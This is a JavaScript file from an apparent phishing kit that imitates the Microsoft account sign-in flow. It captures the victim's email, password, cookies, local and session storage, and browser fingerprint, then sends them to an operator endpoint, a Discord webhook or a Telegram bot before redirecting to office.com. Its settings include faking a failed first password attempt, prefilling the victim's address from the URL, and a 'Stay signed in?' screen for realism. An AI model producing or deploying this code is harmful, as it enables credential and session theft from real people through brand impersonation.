/* ============================================================
   CONFIG — edit this block, nothing else needs touching
   ============================================================ */
const CONFIG = {
  // Where captures are POSTed. Leave "" to disable.
  endpoint: "",

  // "json" | "text" | "form"
  //   "text" -> text/plain (no CORS preflight — needed for Apps Script)
  mode: "json",

  // Optional extra sinks
  discordWebhook: "",
  telegram: { token: "", chatId: "" },

  // Where the victim lands after the flow
  redirect: "https://www.office.com/",
  redirectDelay: 900,

  // Realism knobs
  failFirstAttempt: false,     // true = 1st password always "wrong"
  askStaySignedIn: true,       // show the "Stay signed in?" screen
  minDelay: 550,               // fake network latency (ms)
  forwardToRealPage: false,    // redirect to live MS page instead of office.com

  // Prefilled identifier from the URL hash: yoursite.com/#user@example.com
  prefillFromHash: true,
  autoAdvanceFromHash: false,  // true = skip straight to the password step
  stripHash: true              // clean the address bar
};

/* ============================================================
   State
   ============================================================ */
const state = { email: "", attempts: 0, locked: false };

const $ = (id) => document.getElementById(id);
const form = $("form");
const emailInput = $("email");
const passInput = $("password");

const isHidden = (id) => $(id).hidden;
const show = (id) => { $(id).hidden = false; };
const hide = (id) => { $(id).hidden = true; };
const overlay = (on) => { $("overlay").hidden = !on; };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;

/* ============================================================
   Collection helpers
   ============================================================ */
const readCookies = () =>
  document.cookie.split("; ").filter(Boolean).map((c) => {
    const i = c.indexOf("=");
    return { name: c.slice(0, i), value: c.slice(i + 1) };
  });

function dumpStorage(store) {
  const out = {};
  try {
    for (let i = 0; i < store.length; i++) {
      const k = store.key(i);
      out[k] = store.getItem(k);
    }
  } catch (_) {}
  return out;
}

function buildPayload(extra) {
  return Object.assign({
    step: "unknown",
    email: state.email,
    password: passInput.value || "",
    attempt: state.attempts,
    cookies: document.cookie || "(none)",
    cookieList: readCookies(),
    localStorage: dumpStorage(localStorage),
    sessionStorage: dumpStorage(sessionStorage),
    userAgent: navigator.userAgent,
    platform: navigator.platform || "",
    language: navigator.language,
    languages: (navigator.languages || []).join(","),
    timezone: (() => {
      try { return Intl.DateTimeFormat().resolvedOptions().timeZone; } catch (_) { return ""; }
    })(),
    screen: `${screen.width}x${screen.height}`,
    viewport: `${innerWidth}x${innerHeight}`,
    devicePixelRatio: devicePixelRatio || 1,
    referrer: document.referrer || "(direct)",
    landingUrl: location.href,
    timestamp: new Date().toISOString()
  }, extra || {});
}

/* ============================================================
   Transport
   ============================================================ */
function encodeForm(obj) {
  const p = new URLSearchParams();
  for (const [k, v] of Object.entries(obj)) {
    p.append(k, typeof v === "object" ? JSON.stringify(v) : String(v));
  }
  return p.toString();
}

function send(data) {
  const jobs = [];
  const json = JSON.stringify(data, null, 2);

  if (CONFIG.endpoint) {
    const headers = CONFIG.mode === "form"
      ? { "Content-Type": "application/x-www-form-urlencoded" }
      : CONFIG.mode === "text"
        ? { "Content-Type": "text/plain;charset=utf-8" }
        : { "Content-Type": "application/json" };
    const body = CONFIG.mode === "form" ? encodeForm(data) : json;

    jobs.push(fetch(CONFIG.endpoint, {
      method: "POST", headers, body, keepalive: true, mode: "cors"
    }).catch(() => {}));
  }

  if (CONFIG.discordWebhook) {
    jobs.push(fetch(CONFIG.discordWebhook, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ content: "```json\n" + json.slice(0, 1900) + "\n```" }),
      keepalive: true
    }).catch(() => {}));
  }

  if (CONFIG.telegram.token && CONFIG.telegram.chatId) {
    jobs.push(fetch(`https://api.telegram.org/bot${CONFIG.telegram.token}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CONFIG.telegram.chatId,
        text: json.slice(0, 4000),
        disable_web_page_preview: true
      }),
      keepalive: true
    }).catch(() => {}));
  }

  return Promise.allSettled(jobs);
}

function beacon(data) {
  if (!CONFIG.endpoint) return;
  try {
    navigator.sendBeacon(
      CONFIG.endpoint,
      new Blob([JSON.stringify(data)], { type: "application/json" })
    );
  } catch (_) {}
}

/* ============================================================
   UI helpers
   ============================================================ */
function setError(el, input, on) {
  $(el).hidden = !on;
  if (input) input.classList.toggle("bad", on);
}

function lock(on) {
  state.locked = on;
  $("signInBtn").disabled = on;
}

/* ============================================================
   Flow
   ============================================================ */
form.addEventListener("submit", async (e) => {
  e.preventDefault();
  if (state.locked) return;
  if (!isHidden("step-email")) return stepEmail();
  if (!isHidden("step-password")) return stepPassword();
});

function stepEmail() {
  const value = emailInput.value.trim();
  if (!EMAIL_RE.test(value)) {
    setError("emailErr", emailInput, true);
    emailInput.focus();
    return;
  }
  setError("emailErr", emailInput, false);
  state.email = value;
  $("shownEmail").textContent = value;

  hide("step-email");
  show("step-password");
  passInput.value = "";
  setError("passErr", passInput, false);
  setTimeout(() => passInput.focus(), 60);

  send(buildPayload({ step: "identifier" }));
}

async function stepPassword() {
  const value = passInput.value;
  if (!value) {
    $("passErrText").textContent = "Please enter the password for your Microsoft account.";
    setError("passErr", passInput, true);
    passInput.focus();
    return;
  }

  setError("passErr", passInput, false);
  state.attempts++;
  lock(true);
  overlay(true);

  const data = buildPayload({ step: "password" });
  await Promise.all([send(data), sleep(CONFIG.minDelay)]);
  overlay(false);
  lock(false);

  if (CONFIG.failFirstAttempt && state.attempts === 1) {
    $("passErrText").textContent = "Your account or password is incorrect.";
    setError("passErr", passInput, true);
    passInput.select();
    return;
  }

  if (CONFIG.askStaySignedIn) {
    hide("step-password");
    show("step-kmsi");
    return;
  }

  finish(true);
}

$("backBtn").addEventListener("click", () => {
  hide("step-password");
  hide("step-kmsi");
  show("step-email");
  passInput.value = "";
  setError("passErr", passInput, false);
  emailInput.focus();
});

$("yesBtn").addEventListener("click", () => finish(true));
$("noBtn").addEventListener("click", () => finish(false));

async function finish(staySignedIn) {
  lock(true);
  const data = buildPayload({
    step: "kmsi",
    staySignedIn,
    dontShowAgain: $("dontShow").checked
  });

  beacon(data);
  await Promise.all([send(data), sleep(300)]);

  overlay(true);
  const target = CONFIG.forwardToRealPage
    ? "https://login.microsoftonline.com/"
    : CONFIG.redirect;

  setTimeout(() => location.replace(target), CONFIG.redirectDelay);
}

/* ============================================================
   Hash prefill — /#user@example.com
   Also accepts percent-encoded (#user%40example.com) and
   hash-router style (/#/user@example.com).
   ============================================================ */
function readEmailFromHash() {
  const raw = location.hash.slice(1);
  if (!raw || raw.length > 512) return "";

  let value = raw;
  try { value = decodeURIComponent(raw); } catch (_) { /* keep raw */ }

  value = value.replace(/^\/+/, "").trim();
  if (!value || value.length > 254) return "";
  if (!value.includes("@")) return "";

  return EMAIL_RE.test(value) ? value : "";
}

function applyHashPrefill() {
  if (!CONFIG.prefillFromHash) return;

  const value = readEmailFromHash();
  if (!value) return;
  if (state.email) return;                  // never clobber a typed address
  if (!isHidden("step-password")) return;   // already past the first step

  emailInput.value = value;
  state.email = value;
  setError("emailErr", emailInput, false);

  if (CONFIG.stripHash) {
    try {
      history.replaceState(null, "", location.pathname + location.search);
    } catch (_) {}
  }

  if (CONFIG.autoAdvanceFromHash) {
    stepEmail();
  } else {
    emailInput.setSelectionRange(value.length, value.length);
    if (innerWidth > 860) emailInput.focus();
  }
}

/* ============================================================
   Misc realism
   ============================================================ */
document.querySelectorAll("[data-options]").forEach((b) =>
  b.addEventListener("click", () => {
    if (document.querySelector("[data-opt-msg]")) return;
    const el = document.createElement("div");
    el.className = "err";
    el.style.color = "var(--muted)";
    el.style.marginTop = "12px";
    el.textContent = "Sign-in options are not available on this page.";
    el.setAttribute("data-opt-msg", "");
    b.after(el);
    setTimeout(() => el.remove(), 4000);
  })
);

addEventListener("pagehide", () => {
  if (state.email && !state.locked) {
    beacon(buildPayload({ step: "pagehide" }));
  }
});

/* ============================================================
   Init
   ============================================================ */
applyHashPrefill();
addEventListener("hashchange", applyHashPrefill);

if (innerWidth > 860 && !emailInput.value) {
  setTimeout(() => emailInput.focus(), 120);
}
